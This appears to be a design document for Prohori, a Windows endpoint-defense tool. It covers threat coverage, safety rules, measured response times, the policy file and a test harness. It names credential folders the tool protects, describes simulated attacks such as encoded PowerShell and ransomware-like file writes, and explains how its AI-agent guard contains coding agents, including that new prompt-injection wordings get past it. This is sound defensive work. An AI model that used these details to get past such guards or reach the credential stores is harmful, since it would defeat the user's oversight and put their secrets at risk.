# Endpoint defense

Prohori is growing from a log-analysis tool into a real-time defender for your own Windows PC:
it will watch processes, files, the network and devices, and contain a threat early enough to
keep its **blast radius** small. This page is the design every endpoint feature follows: the
threats it covers, what it adds to Windows Security, the safety rules for your PC, the speed
targets, the policy file and how to recover.

> **Status: v2.0.0.** The service watches live Windows
> events and Sysmon in observe mode, keeps a tamper-evident audit log and runs a daily security
> checkup; the response engine acts only under a policy you write. The
> [AI-agent guard](#ai-agent-guard) checks what AI coding agents propose before it runs. Version
> 2.0.0 adds the end products ([roadmap](../README.md#roadmap)).

## Contents

- [What it adds to Windows Security](#what-it-adds-to-windows-security)
- [Threats covered](#threats-covered)
- [Safety rules for your PC](#safety-rules-for-your-pc)
- [Speed targets](#speed-targets)
- [How it fits together](#how-it-fits-together)
- [Ready-made policies](#ready-made-policies)
- [The policy file](#the-policy-file)
- [Commands](#commands)
- [Testing without a real PC](#testing-without-a-real-pc)
- [Scenarios](#scenarios)
- [The audit log](#the-audit-log)
- [The response engine](#the-response-engine)
- [The service](#the-service)
- [Live Windows events](#live-windows-events)
- [Security checkup](#security-checkup)
- [AI-agent guard](#ai-agent-guard)
- [Browser extensions](#browser-extensions)
- [Suspicious programs and scripts](#suspicious-programs-and-scripts)
- [What starts by itself](#what-starts-by-itself)
- [Ransomware](#ransomware)
- [The vault](#the-vault)
- [Spreading to other computers](#spreading-to-other-computers)
- [Programs that take orders](#programs-that-take-orders)
- [Limits for programs](#limits-for-programs)
- [Saved passwords and keys](#saved-passwords-and-keys)
- [Camera and microphone](#camera-and-microphone)
- [The network around you](#the-network-around-you)
- [What the PC starts from](#what-the-pc-starts-from)
- [New drivers](#new-drivers)
- [What is plugged in](#what-is-plugged-in)
- [May I open this file?](#may-i-open-this-file)
- [Programs with holes attackers use](#programs-with-holes-attackers-use)
- [Known passwords](#known-passwords)
- [Files you watch](#files-you-watch)
- [Programs on sticks and disk images](#programs-on-sticks-and-disk-images)
- [Programs nobody vouches for](#programs-nobody-vouches-for)
- [One story](#one-story)
- [Try it yourself](#try-it-yourself)
- [Attacks on Prohori itself](#attacks-on-prohori-itself)
- [Linux](#linux)
- [macOS](#macos)
- [Recovery](#recovery)
- [Limitations](#limitations)

## What it adds to Windows Security

Prohori adds to Windows Security; it does not replace it.

- **Defender stays on.** Microsoft Defender's signatures, cloud protection, AMSI and tamper
  protection run in Microsoft-signed kernel and protected components that no free project can
  copy. Prohori turns those features on, checks that they stay on, and adds what Defender
  lacks: a guard for AI coding agents, MCP and supply-chain checks, canary files, local-network
  and boot drift checks, a tamper-evident audit log, containment that can be undone, and advice
  in plain words. You need nothing beyond Windows and Prohori.
- **No kernel driver.** A Windows driver must be signed through Microsoft with a paid
  certificate. Blocking *before* a program runs therefore comes from Windows features Prohori
  configures (Defender real-time protection, Controlled Folder Access, SmartScreen, attack
  surface reduction rules where the Windows edition has them, the firewall, Memory Integrity).
  Prohori's own containment runs in user mode: within a second *after* an event, not before
  it.
- **AI agents.** The agent guard covers agents routed through it (coding-agent hooks, the MCP
  proxy, `prohori guard exec`). Other agents are still watched by the process, file and network
  sensors.
- **Administrators.** An attacker with administrator rights can stop Prohori. A hash-chained
  audit log and a heartbeat make that visible; Defender's tamper protection stays the strong
  layer.
- **Other systems.** On [macOS](#macos) the service watches and tells, and can do little against what it finds. [Linux](#linux) has the service, the responses, rules of its own and the
  checkup from v1.8.0; the watchers of Windows' own places do not run there.

## Threats covered

Six sectors. **N**: Prohori detects and contains. **W**: a Windows feature Prohori turns on and
keeps checked. **D**: Prohori detects, you decide. **P**: partial, with the limit stated.
**X**: left out, with the reason under [What is left out](#what-is-left-out). Prohori contains only what your [policy](#the-policy-file)
tells it to; without one it reports. Every **N** below is contained under the level `protect` of the [ready-made policies](#ready-made-policies), or by the
agent guard, which needs none; a test holds the table against both.

| Code | Threat | Planned for | Coverage |
| --- | --- | --- | --- |
| S1.1 | Worms | v1.6.0, v1.7.0 | N, W |
| S1.2 | Trojans | v1.5.0, v1.6.0 | N, W |
| S1.3 | Ransomware | v1.6.0 | N, W |
| S1.4 | Rootkits | v1.3.0, v1.6.0, v1.7.0 | W; P for hidden processes |
| S1.5 | Spyware | v1.7.0 | N for credential stores, D for camera and microphone; X screen capture |
| S1.6 | Keyloggers | v1.7.0 | D (from 1.10: Windows' own reports about who follows the keyboard) |
| S1.7 | Adware | v1.5.0, v1.6.0 | D |
| S1.8 | Cryptojackers | v1.6.0 | N |
| S1.9 | Botnets | v1.6.0 | N |
| S1.10 | Fileless malware | v1.6.0 | N, W |
| S1.11 | Logic bombs | v1.6.0 | D |
| S1.12 | Phishing and social engineering | v1.5.0, v2.0.0 | N; X download sandbox |
| S1.13 | Zero-day exploits | v1.3.0, v1.6.0, v1.8.0 | P, W |
| S2.1 | Polymorphic evasion by AI-driven malware | v1.6.0, v1.8.0 | N |
| S2.2 | Autonomous vulnerability hunting | v1.6.0 | N |
| S2.3 | Living-off-the-land tools | v1.6.0 | N |
| S2.4 | Indirect prompt injection | v1.4.0 | P: known patterns in content routed through Prohori; new wordings get through ([measured](AGENT_BENCHMARK.md)) |
| S2.5 | Compute and bandwidth hijacking | v1.6.0 | N |
| S2.6 | Coordinated agent swarms | v1.6.0, v1.8.0 | D |
| S2.7 | Log tampering and self-concealment | v1.3.0 | N for Prohori's log (PRH-WIN-010), D for Windows logs (PRH-WIN-005) |
| S2.8 | Spear-phishing and deepfakes | v1.4.0, v1.5.0 | P; X deepfake media |
| S3.1 | Your AI assistant deleting too much | v1.4.0 | N for guarded agents |
| S3.2 | Configuration and registry corruption | v1.4.0 | N |
| S3.3 | Unsafe shortcuts to finish a task | v1.3.0, v1.4.0 | N |
| S3.4 | Made-up fixes and cover-ups | v1.3.0, v1.4.0 | N |
| S3.5 | Secrets handled carelessly | v1.4.0 | P: known kinds of keys and files; disguised ways out get through ([measured](AGENT_BENCHMARK.md)) |
| S3.6 | Messages or uploads sent by mistake | v1.4.0 | N |
| S3.7 | Fast, compounding mistakes | v1.4.0 | N |
| S3.8 | Poisoned agent memory files | v1.4.0 | N |
| S4.1 | Compromised packages, dependency confusion | v1.5.0 (names and lockfiles: `prohori pkg`) | N, D |
| S4.2 | MCP server and tool poisoning | v1.4.0 | P: servers run through the proxy, with pins in your home folder |
| S4.3 | Poisoned models, unsafe deserialization | v1.1.0 (Prohori's own models), v1.5.0 (any model file: `prohori model scan`) | D |
| S4.4 | Hijacked browser extensions | v1.5.0 (`prohori extensions check`) | D, N; X extension storage isolation |
| S5.1 | Cookie and sign-in token theft | v1.7.0 | N (on the first read, not before) |
| S5.2 | ARP, DNS and rogue Wi-Fi interception | v1.7.0 | D, W: asks whether to cut the PC off; X TLS-downgrade blocking |
| S5.3 | Attacks spreading from other devices on the network | v1.7.0 | N, W |
| S5.4 | Stolen API keys and cloud quota | v1.4.0, v1.7.0 | P; X per-key spend for every app |
| S6.1 | Malicious USB devices posing as keyboards | v1.7.0 | N; X typing-speed detection |
| S6.2 | UEFI and BIOS bootkits | v1.3.0, v1.7.0 | D, W |
| S6.3 | DMA attacks | v1.3.0, v1.7.0 | W, D |
| S6.4 | Evil maid and cold boot | v1.7.0 | P; X clearing memory on sleep |

### What is left out

| Left out | Why | Instead |
| --- | --- | --- |
| Screen-capture detection | Windows gives no event when a program captures the screen | Defender and the rules for untrusted programs |
| Typing-speed USB detection | Measuring typing speed needs a global keyboard hook, which is itself keylogger behaviour | A new keyboard locks the screen and asks |
| Download sandbox | Windows Sandbox is not in Windows Home | A downloaded program's first run is held until you approve it |
| TLS-downgrade blocking | Needs Prohori to intercept TLS, a bigger risk than the threat | Watching trusted root certificates, encrypted DNS and Wi-Fi changes |
| Per-key API spend for every app | Needs TLS interception | Key-file protection, a budget for Prohori's own calls, provider budget alerts |
| Deepfake media detection | Needs large media models and is unreliable | Urgency and spoofing checks on links and attachments |
| Clearing memory on sleep | Kernel only | The checkup tells whether Windows asks for the sign-in after sleep; hibernation and encryption advice |
| Extension storage isolation | Browsers already isolate extensions | Permission and version history |

## Safety rules for your PC

Every endpoint feature follows these rules. A feature that cannot follow one is not built.

| Rule | What it means |
| --- | --- |
| R1 Observe first | The default mode is `observe`: alerts only. `ask` (Prohori proposes, you approve) and `enforce` (Prohori acts, then tells you) are turned on per playbook, under a global ceiling. |
| R2 Never-touch list | Windows' critical processes, Microsoft Defender and Prohori itself are never acted on. The list is built in; no policy can change it. |
| R3 Undo first | Suspend, never kill by default; disable, never delete; quarantine moves a file and records how to restore it; firewall rules carry the group `Prohori` and an expiry; network isolation keeps loopback and ends after 15 minutes unless you extend it. |
| R4 Recovery without Prohori | A plain PowerShell script that needs no Python undoes everything Prohori did; the service undoes expired actions at start-up; `prohori respond release --all` undoes everything at once. See [Recovery](#recovery). |
| R5 Prohori limits itself | Too many enforcing actions in a minute drop Prohori to `ask` and raise an alert. |
| R6 Protected install | The service runs only from `C:\Program Files\Prohori`, with its policy and state in `C:\ProgramData\Prohori`, which only administrators can change. Weakening the policy needs administrator approval, so an AI agent running as you cannot allow-list itself. |
| R7 No lockouts | "Lock" means the Windows lock screen (you sign in again as usual); Prohori never blocks your keyboard or changes permissions on your folders; isolation always expires. |
| R8 Tests never act on a real PC | Unit tests use a fake operating system. Real containment is tested only on disposable CI machines, against helper processes the test started itself. |
| R9 No real malware | Attack-like text in tests is defanged and assembled at run time; there are no samples and no EICAR file in the repository. |
| R10 Measured speed | The targets below are measured by drills, and the docs say what can happen before Prohori reacts. |
| R11 Privacy | Telemetry stays on the PC. Prohori never records keystrokes, screen contents or clipboard contents. Archiving deleted files is opt-in. |
| R12 Development safety | Developers never install the service or turn on `enforce` on a real user's PC; the user does that from the guide, after creating a System Restore point. |

## Speed targets

Checked by drills on GitHub's Windows machines ([measured](#measured-from-start-to-finish-live-drills)):

| From | To | 95th percentile |
| --- | --- | --- |
| Event | Alert | under 1 s |
| Alert | Containment | under 0.5 s |
| A canary file touched | The writing process suspended | under 2 s |

A few files can change before a process is suspended. Controlled Folder Access is what blocks
writes to protected folders up front, which is why Prohori keeps it on.

### Prohori's own share: event to decision

Of the 1 s from event to alert, Prohori's own part (rules and the policy decision) has a budget
of 50 ms at the 95th percentile; the rest is left for Windows and Sysmon to deliver the event.
`scripts/endpoint_latency.py` measures it on the low-latency path with every built-in rule
loaded:

<!-- endpoint-latency:start -->
Generated from `results/endpoint_latency.json` by `scripts/endpoint_latency.py`, run on 2026-12-25 with Prohori 1.12.0 and Python 3.13.14 on Windows 11 (AMD64, 12 logical CPUs). 2,000 events after 200 warm-up events, 158 rules loaded, alerting on PRH-PROC-002. Do not edit by hand.

| p50 | p95 | p99 | Slowest | Target (p95) |
| ----: | ----: | ----: | --------: | -------------: |
| 0.41 ms | 0.61 ms | 0.93 ms | 2.06 ms | under 50 ms (meets) |
<!-- endpoint-latency:end -->

This is measured on `FakeOS`, so it leaves out reading events from Windows; the
[live drills](#measured-from-start-to-finish-live-drills) measure the whole chain on a real machine.

### Measured from start to finish: live drills

GitHub's Windows runners play harmless versions of attacks against the installed service, with every change to Prohori's endpoint code
(step 75b, ADR-0143). The time counts from the start of the harmful act until Prohori alerted, slowed the program down or froze it. A
drill that takes longer than its limit fails:

<!-- live-drills:start -->
Generated from `results/live_drills.json` by `scripts/live_drills.py`: 8 runs of the live tests on GitHub's Windows runners. Do not edit by hand.

| Covers | What happens | Prohori | Median | Slowest | Limit | Times |
| --- | --- | --- | ---: | ---: | ---: | ---: |
| S1.10 | Hidden PowerShell with an encoded command | frozen | 1.5 s | 1.5 s | 5 s | 8 |
| S2.3 | PowerShell script written to hide itself | frozen | 1.0 s | 1.5 s | 5 s | 8 |
| S1.2 | Downloaded program without a signature | held | 1.5 s | 1.5 s | 5 s | 8 |
| S1.2 | Unsigned program started the first time | held | 1.3 s | 1.5 s | 5 s | 8 |
| S1.3 | Program that rewrites a folder | frozen | 1.5 s | 1.5 s | 10 s | 8 |
| S1.3 | Program that changes files in place | whole tree frozen | 2.5 s | 3.1 s | 10 s | 8 |
| S1.3 | Program that renames and changes files | whole tree frozen | 2.5 s | 3.1 s | 10 s | 8 |
| S1.3 | The same, one file a second | whole tree frozen | 2.5 s | 3.1 s | 10 s | 8 |
| S1.3 | Program that leaves random files | whole tree frozen | 2.5 s | 3.0 s | 10 s | 8 |
| S1.3 | Program that encrypts in place and renames | alerted | 2.6 s | 4.1 s | 10 s | 8 |
| S1.2 | Unsigned program started from a disk image | alerted | 0.8 s | 1.4 s | 5 s | 8 |
| S5.1 | Program that opens false passwords | alerted | 1.4 s | 1.7 s | 5 s | 8 |
| S1.10 | Library put under an honest program | alerted | 1.8 s | 1.9 s | 5 s | 8 |
| S1.6 | Script that follows the keyboard | alerted | 3.3 s | 3.5 s | 5 s | 8 |
| S1.5 | Program that may read a browser's memory | alerted | 1.8 s | 1.8 s | 5 s | 8 |
| S1.9 | Unsigned program that reaches a listed address | alerted | 3.9 s | 4.1 s | 5 s | 8 |
| S1.9 | Unsigned program that looks up made-up names | alerted | 4.8 s | 5.2 s | 60 s | 8 |
| S1.9 | Unsigned program that reports every 6 seconds | alerted | 51.4 s | 51.8 s | 120 s | 8 |
| S1.9 | Unsigned program that waits for calls | alerted | 6.0 s | 10.7 s | 45 s | 8 |
| S1.3 | Change of a file you watch | alerted | 60.8 s | 60.8 s | 90 s | 8 |
| S1.1 | Program that tries many ports | frozen | 3.5 s | 3.5 s | 10 s | 8 |
| S1.8 | Program that takes the processor | slowed down | 16.1 s | 16.5 s | 60 s | 8 |
| S1.8 | The same, when it goes on | frozen | 41.8 s | 42.3 s | 120 s | 8 |
| S5.1 | Program that reads saved passwords | frozen | 1.1 s | 1.2 s | 5 s | 8 |
| S1.5 | Unknown program at the microphone | alerted | 5.4 s | 6.3 s | 15 s | 8 |
| S3.1 | AI agent's program that deletes files | alerted | 3.5 s | 3.5 s | 10 s | 8 |
| S5.2 | Added certificate authority | alerted | 8.5 s | 15.6 s | 45 s | 8 |
| S6.2 | Unsigned file where the PC starts from | alerted | 41.1 s | 41.2 s | 90 s | 8 |
| S1.4 | Unsigned driver registered | alerted | 63.0 s | 63.8 s | 120 s | 8 |
<!-- live-drills:end -->

- **The runner is a fast, clean PC in a data centre.** Yours may be slower. `prohori drill pc` [tells](#try-it-yourself).
- **The rows about the start of the PC and drivers** count from the start of the service, which looks 40 and 60 seconds after it. While it runs, it looks every 10 and
  5 minutes, so there it can take that long.
- **The rewritten folder** was missed twice in about 14 runs before the fix of the reused process numbers (1.6.0), and never since.
- **What has no row** was not measured: network changes such as another router, a weaker Wi-Fi, a real new keyboard, firmware.

## How it fits together

```text
sensors -> Event -> rules and detectors -> Alert -> policy decision -> response -> audit log
```

- **Sensors** turn Windows events (Sysmon, Security, PowerShell, Defender and others),
  processes, files, network, devices and power changes into the existing `Event` schema.
- **YAML rules** in the existing format, and stateful detectors for what rules cannot express
  (bursts of renames, regular beacons, ARP changes), raise `Alert`s.
- **The low-latency path** evaluates each event as soon as it arrives. Log files are
  held up to five minutes so lines that arrive out of order are put back in order; a
  live Windows event channel delivers in time order, so endpoint events skip that wait
  and a single-event rule alerts at once. An event older than the last one evaluated
  is counted as late: the single-event rules still evaluate it, the threshold and sequence
  rules do not (ADR-0073), and the scenario harness fails on any. Responses
  are decided on alerts, never on incidents, which wait to group related alerts.
- **The policy** decides what to do about each alert: the [decision](#how-a-decision-is-made)
  below, which `prohori policy explain` already runs.
- **The response engine** carries out actions and records how to undo each one.
- **The audit log** is append-only and hash-chained, so a gap or an edit shows.
- **The service** runs elevated; the command line and the apps talk to it and never act on the
  system themselves.

## Ready-made policies

You do not have to write a policy. Three levels are ready:

| Level | What Prohori does |
| --- | --- |
| `watch` | Tells you and changes nothing. This is what the service does without a policy too. |
| `ask` | Wants to act and [waits for your answer](#answering-a-question). The program in question runs on meanwhile. |
| `protect` | Acts at once and tells you. Everything it does can be undone; where honest programs do the same, it asks. |

```powershell
prohori policy init --level ask       # asks you, then for administrator rights, and puts it into force
prohori policy show                   # what is in force, in plain words
prohori policy init --level protect -o policy.yml   # only write it to a file, to look at or change
```

```text
Level protect. Prohori acts at once and tells you. Everything it does can be undone; where honest programs do the same, it asks.
several-signs: Several different signs of an attack belong together
    Prohori will freeze the program and cut the program off the network.
...
```

- **Begin with `watch`,** look at `prohori story list` and `prohori summary` for some days, then go up. The three differ in their modes only, so you see
  beforehand what `protect` would have done.
- **`protect` can stop an honest program,** most likely a downloaded one without a signature, or an administrator's own scripts. About a clean-up that deletes a hundred documents in one go it asks. A held program stands still until
  `prohori respond undo ID`; the [window](#messages-on-your-screen) says so. An `allow` entry keeps it from happening again.
- **The policy before it is kept** beside it as `policy.before-<time>.yml`. A policy you wrote by hand is only put aside with `--replace`. If you add folders,
  exceptions or limits to a level, it stays that level.
- **Only the name of the level crosses the administrator prompt.** The text comes from the installed service, so no program of the user can slip in another one.
- **An AI agent is refused** `policy init` by the [guard](#ai-agent-guard).
- `prohori drill pc` says under which level it ran.

## The policy file

One YAML file, `C:\ProgramData\Prohori\policy.yml` once the service exists. Today, pass any file
to the commands below. [samples/policy.yml](../samples/policy.yml) is a working example.

```yaml
version: 1
mode: observe                 # global ceiling: observe | ask | enforce
protected_paths:              # added to the built-in list
  - '%USERPROFILE%\Documents'
allow:
  - id: onedrive-sync
    rule: PRH-PROC-003
    match: {process.executable: 'C:\Program Files\Microsoft OneDrive\OneDrive.exe'}
    signer: Microsoft Corporation
    reason: OneDrive starts helper programs while syncing
    owner: me
    expires: 2027-05-01
playbooks:
  - id: ransomware
    when: {rule: 'PRH-RANSOM-*', severity: '>=high'}
    do: [suspend_process, block_process_network]
    mode: ask                 # capped by the global mode
    ttl: 30m
quotas:
  - id: compute
    process: '*'
    cpu_percent: 90
    for: 10m
    do: [lower_priority, alert]
```

| Key | Meaning |
| --- | --- |
| `version` | Required; `1` is the only version. |
| `mode` | The global ceiling, default `observe`. No playbook goes above it. |
| `protected_paths` | Folders added to the built-in ones (`%SystemRoot%`, `%ProgramFiles%`, `%ProgramFiles(x86)%`, `%ProgramData%\Prohori`, the key folders `.ssh`, `.aws`, `.azure`, `.config\gcloud`, `.kube`, `.gnupg` and `.docker` in your profile, and any `.git` folder). Each must be absolute (a drive, `%VARIABLE%`, `~` or `/`). The response engine never moves files out of them, the AI-agent guard refuses deletes in them, and the ransomware defenses will use them. |
| `allow` | Reviewed exceptions in the [suppression format](RULES.md#suppressions-and-allow-lists): `id`, `rule` (an id, a list or `*`), `match` (field matchers on the alert's entities), `reason`, `owner`, `expires`, and optionally `signer`, which must equal the alert's `process.signer` (letter case ignored). An entry applies up to and including its `expires` day, judged by the alert's time. |
| `playbooks` | An action on a process needs an alert that names one: those of the `PRH-EXEC-*`, `PRH-PRIV-*`, `PRH-INJ-*`, `PRH-RANSOM-*`, `PRH-SPREAD-*` and `PRH-C2-*` rules, PRH-SPY-001 to 003 and 005, PRH-STORY-001 and PRH-WIN-018 to 020 do ([RULES.md](RULES.md#process-behaviour-rules-from-16)). Keys: `id`; `when` with `rule` (a pattern or a list; `*` stands for any characters, letters are capitals) and optionally `severity` (`high`, or `'>=high'` in quotes, since a leading `>` is YAML syntax); `do`, the actions; `mode`, default `observe`; `ttl`, how long an action lasts before it is undone, 1m to 7d, default 15m. |
| `audit` | `copy_to`: a [second folder](#a-second-folder-for-the-logs-state) for the signed state of the audit log. |
| `messages` | [Windows on your screen](#messages-on-your-screen): `screen`, `alerts`, `per_hour`, `send`, `weekly`. |
| `vault` | [Protected copies](#the-vault): `folders` (whole paths, at most 50), `every`, `keep_days`, `max_total_gb`, `max_file_mb`. |
| `watch` | [Files and folders](#files-you-watch) to tell of when anything in them changes: whole paths, at most 50. |
| `guard` | The AI-agent guard's limits: `bulk_delete_files` (1 to 1,000,000, default 100); `velocity` with `actions` (5 to 10,000, default 40) `per` a window (10s to 1h, default `1m`); `snapshots` with `max_file_mb` (default 32), `max_action_mb` (default 64), `max_total_mb` (default 1024) and `keep_days` (default 14); `secrets` with `allow_paths`, up to 100 patterns (`*/tests/fixtures/*`) for files where fake keys are expected, which the [secret checks](#secrets) skip; `mcp`, a list of allow-lists for [MCP tools](#mcp-servers): `server`, `tool` (default `*`, every tool), and `paths` (folders its path arguments must be inside), `hosts` (hosts its URL arguments may name, `*.example.com` for subdomains) or `deny: true`. |
| `quotas` | Resource limits: `id`, `process` (a name pattern), `cpu_percent` and/or `memory_mb`, `for` (10s to 1d), and `do` (only `alert`, `lower_priority`, `suspend_process`). See [Limits for programs](#limits-for-programs). |

Ids are unique across `allow`, `playbooks` and `quotas`. A `never_touch` key is refused: the
list is built in.

### Actions

| Action | Needs the alert to name | What it does | Undo |
| --- | --- | --- | --- |
| `alert` | nothing | nothing more: the alert is the notice | nothing to undo |
| `suspend_process` | `process.pid` and its executable or name | suspends every thread | resume (stays until undone) |
| `suspend_process_tree` | as above | suspends it, what it started, and the script or program of the same folder that started it | resumes them all (stays until undone) |
| `kill_process` | as above | ends the process | none: avoid it; suspending is as fast and can be undone |
| `lower_priority` | as above | idle priority | the old priority comes back after the TTL |
| `block_process_network` | a process (`process.pid`, or `process.executable` alone) | firewall blocks for its program, both directions | removed after the TTL |
| `snapshot_targets` | an existing `file.path` or `process.executable`, or a `registry.path` | copies the files and exports the registry key | nothing to undo; the copies stay |
| `block_address` | `destination.ip`, else `source.ip` | firewall blocks for that address, both directions | removed after the TTL |
| `quarantine_file` | `file.path` | moves the file to the quarantine with a record, denies running it | moved back, byte-identical (stays until undone) |
| `disable_persistence` | what [starts by itself](#what-starts-by-itself): a registry value, service, scheduled task or file in a Startup folder | switches it off; what runs already runs on | it is put back exactly as it was |
| `isolate_host` | nothing | blocks every address except loopback | removed after the TTL |
| `lock_screen` | nothing | the Windows lock screen | sign in as usual |
| `suspend_agent_tree` | `extra.agent_root` (an AI agent's process tree) | suspends the agent and every program it started that is still running | resume them all (stays until undone) |
| `restore_agent_files` | `extra.agent_root` | copies the files the tree deleted back from the copy of the agent's working folder | removes the files put back, unless changed since |

### How a decision is made

The decision is a pure function of the alert and the policy: no clock, no files, no system
calls, so `explain` shows exactly what the service will decide.

1. A suppressed alert, or one an `allow` entry covers, gets no actions.
2. The **first** playbook in file order whose rule and severity match is used. Others that also
   match are listed by `explain`, never added.
3. If the alert names a process on the never-touch list, there are no actions, whatever the
   policy says. Only the process an action would act on counts: a protected *parent*
   (`explorer.exe` starts most programs) does not protect its child.
4. Actions whose target the alert does not name are left out, with the reason.
5. The playbook's mode is capped by the global mode. The outcome is `nothing`, `observe` (the
   alert is shown; the actions are listed only), `ask` or `enforce`.

### The never-touch list

Matched by process name, letter case ignored, with or without `.exe`, from any path form
(`C:\…`, `c:/…`, `\\?\…`): System, Registry, Secure System, Memory Compression, smss, csrss,
wininit, winlogon, services, lsass, LsaIso, fontdrvhost, svchost, dwm, explorer, and Microsoft
Defender and Windows Security (MsMpEng, NisSrv, MpDefenderCoreService, MpCmdRun,
SecurityHealthService, SecurityHealthSystray, smartscreen); process ids 0 and 4; and anything
under `C:\Program Files\Prohori\`.

**Everything else in Windows' own folder is left alone too,** whatever it is called, except programs that
run what somebody else wrote (PowerShell, the command prompt, script hosts) and the tools for
administration that attackers use as well. Up to 1.11 only the list above counted, and at the level
`protect` Prohori froze Sysmon, for which every program that starts waits: the whole PC stood still.

A name counts where Windows keeps such a program, or where the place is not known. An `svchost.exe` in a
user folder is no part of Windows and can be held like any other program.

**Two more safeguards, for what no list can know** (ADR-0190):

- **Every freeze is tried out.** A small program has to start and end within 8 seconds afterwards. If it
  does not, the PC is waiting for what was frozen: it is let go at once, the audit log says so, and it is
  not frozen again until the service restarts.
- **A signed program is asked about first.** Browsers, mail programs, backups and other security programs are
  signed by their makers. Under the ready-made levels Prohori freezes one or cuts it off only after you said
  yes, except for the few signs no honest program gives: a real decoy changed, documents replaced by
  unreadable files, backups destroyed, or several different signs together. For a signed service of Windows
  that holds under any policy. A signature says nothing about what PowerShell, Python or Node.js run, so
  those are held like unsigned programs.

**The way back depends on nothing** (ADR-0190):

- An undo is carried out also when it cannot be written down, as on a full disk, and one that fails does not
  keep the others.
- Firewall rules carry their end with them. When the service starts, and every five minutes while its journal
  cannot be trusted, it removes those whose time is over. `respond release --all` and `service uninstall`
  remove every rule of Prohori, whatever the journal says, and uninstall stops if one is left.
- What you let go is not held again after the same rule; Prohori asks from then on. Another start of the
  program is judged anew.
- `respond release --all` does not take away files Prohori put back for you. `respond undo ID` does.

## Commands

```bash
prohori policy validate samples/policy.yml
prohori policy explain samples/alerts/endpoint-alerts.jsonl --policy samples/policy.yml
```

```text
alr-0bc6cf96c010efbabaaad6a3  PRH-RANSOM-002 (critical)  A program changed or deleted a decoy file
  outcome: ask: Prohori would propose these actions and wait for you
  actions: suspend_process, block_process_network for 30m
  why: playbook 'ransomware' matches (rule PRH-RANSOM-*, severity critical)
  also matched, not used: suspicious-processes (first match wins)
alr-72acc483d3c26cec5b552294  PRH-EXEC-001 (high)  A document reader, mail or chat program started a script
  outcome: nothing would be done
  why: process.executable 'C:\Windows\explorer.exe' is on the built-in never-touch list; Prohori never acts on it, whatever the policy says
alr-eac36bcf86ec6b2504597c15  PRH-PROC-003 (medium)  New Windows service
  outcome: nothing would be done
  why: allow entry 'onedrive-sync' covers it: OneDrive starts helper programs while syncing

Nothing was done: `prohori policy explain` never acts.
```

- `validate FILE` prints every problem with its line and field path and exits `2`. Warnings
  (an expired allow entry, a playbook mode above the global mode, `kill_process`, a rule
  pattern that matches no built-in rule, an action on a process for rules whose alerts name none,
  `mode: enforce`) are printed with exit code `0`.
- `explain ALERTS [--policy FILE] [--alert ID] [-f table|json]` reads one alert, an array, or
  the JSON Lines of `prohori detect -f json` (`-` for standard input). Without `--policy` it
  uses the built-in policy, which only observes.
- `prohori policy reload` lets the running service read its policy file again (administrator
  rights needed). If the file has mistakes, the old policy stays in force and they are shown.

The sample alerts name processes. Of the built-in rules, PRH-EXEC-*, PRH-PRIV-*, PRH-INJ-* and PRH-WIN-018 to 020 do so; alerts of the others name an
account and a host, so actions on a process are left out.

## Testing without a real PC

Every endpoint feature reads and acts on the machine through one interface,
`prohori.endpoint.os.OperatingSystem`: list processes, suspend, resume, end or reprioritise
one, add and remove firewall blocks, move, copy and hash files, deny running a file, read,
export, set and remove registry values, list devices, lock the screen, and read the clock.
Tests run on `FakeOS`, an in-memory Windows machine; nothing in the test suite touches a real
PC (rule R8). The real backend, `WindowsOS`, is checked two ways: unit tests replace every part
that would reach the machine and check the commands it builds; live tests in `tests_live/` run
it for real, only on disposable GitHub Windows runners. An autouse test fixture makes building
the real backend fail in the unit tests, and the live tests are collected only when Windows,
`GITHUB_ACTIONS`, `RUNNER_OS` and `PROHORI_LIVE_OS_TESTS=1` all say so.

- **Processes are named by pid and start time.** Windows reuses process ids, so an action is
  refused (`ProcessChangedError`) when the pid now belongs to a process that started at another
  time. `FakeOS` reuses the ids of processes that ended, so this is tested.
- **Firewall rules** can only be blocks in the `Prohori` group with an expiry in the future
  (rule R3); anything else is refused.
- **The machine starts like a real one**, with System, lsass, Defender, explorer and the other
  processes on the never-touch list. Windows-protected ones (System, lsass, Defender, ...)
  refuse to be suspended, as on a real PC.
- **Every call is recorded**, reads included, so a test can check what was done and what was
  not.
- **Scripted activity** (`start_process`, `write_file`, `set_registry`, `connect`, `resolve`,
  `plug_device`, `power`, ...) changes the machine and produces the events a sensor would
  report, with the action names the Sysmon parser uses (`process.created`, `file.created`,
  `registry.value_set`, `network.connection`, `dns.query`), plus `process.terminated`,
  `file.modified`, `device.connected`, `device.removed` and `host.<state>`. They run through the
  existing rules like any other event.
- **Time moves only when a test says so**, so results never depend on the speed of the machine.

## Scenarios

A scenario is a YAML script of timed activity on `FakeOS` and the alerts and decisions it should
lead to. The harness (`prohori.endpoint.scenario`) replays it through the built-in rules and the
policy on the low-latency path, and reports every difference; a replay is deterministic. A
scenario with `expect.actions` also has the response engine carry the decisions out on that made-up machine, compares what was done,
and checks that everything can be taken back. Without it the scenario checks decisions only and fails if the machine was acted on at all. An event that
was not evaluated fails it in any case.
[samples/endpoint/office-macro.yml](../samples/endpoint/office-macro.yml) is a worked example (and
[suspend-and-ask.yml](../samples/endpoint/suspend-and-ask.yml) shows a hold):

```yaml
name: office-macro
description: Word starts cmd.exe, which writes an encrypted-looking file and calls out.
policy: {version: 1, mode: ask, playbooks: [{id: office-shell, when: {rule: PRH-PROC-002},
         do: [suspend_process, isolate_host], mode: ask}]}
steps:
  - {at: 0, do: start_process, name: word, executable: 'C:\...\WINWORD.EXE'}
  - {at: 4.2, do: start_process, name: shell, parent: word, executable: 'C:\Windows\System32\cmd.exe'}
  - {at: 4.5, do: write_file, path: 'C:\Users\me\Documents\notes.txt.locked', by: shell, entropy: 7.98}
expect:
  alerts: [PRH-PROC-002]
  decisions:
    - {rule: PRH-PROC-002, outcome: ask, actions: [isolate_host], dropped: [suspend_process]}
```

- `at` is seconds since the start; steps never go back in time.
- `do` is one of `start_process` (`name`, `executable`, `parent`, `command_line`, `user`,
  `signer`), `end_process` (`process`), `write_file` (`path`, `by`, `size`, `entropy`),
  `delete_file`, `set_registry` (`path`, `data`, `by`), `connect` (`ip`, `port`, `by`, `domain`),
  `resolve` (`question`, `by`), `run_script` (`text`, `by`: a PowerShell script), `plug_device` (`id`, `type`, `name`, `vendor_id`, `product_id`,
  `bus`), `unplug_device` (`id`) and `power` (`state`).
- Processes are named with `name` and referred to by that name in `parent`, `by` and
  `process`; `explorer` and `system` are always running.
- `policy` is a policy document; without one, the built-in policy only observes.
- `expect.alerts` lists the rule ids in the order they are raised; `expect.decisions`, if
  given, the outcome, actions and left-out actions for each; `expect.actions`, if given, what was done in order: `action`, `status` (`done` unless
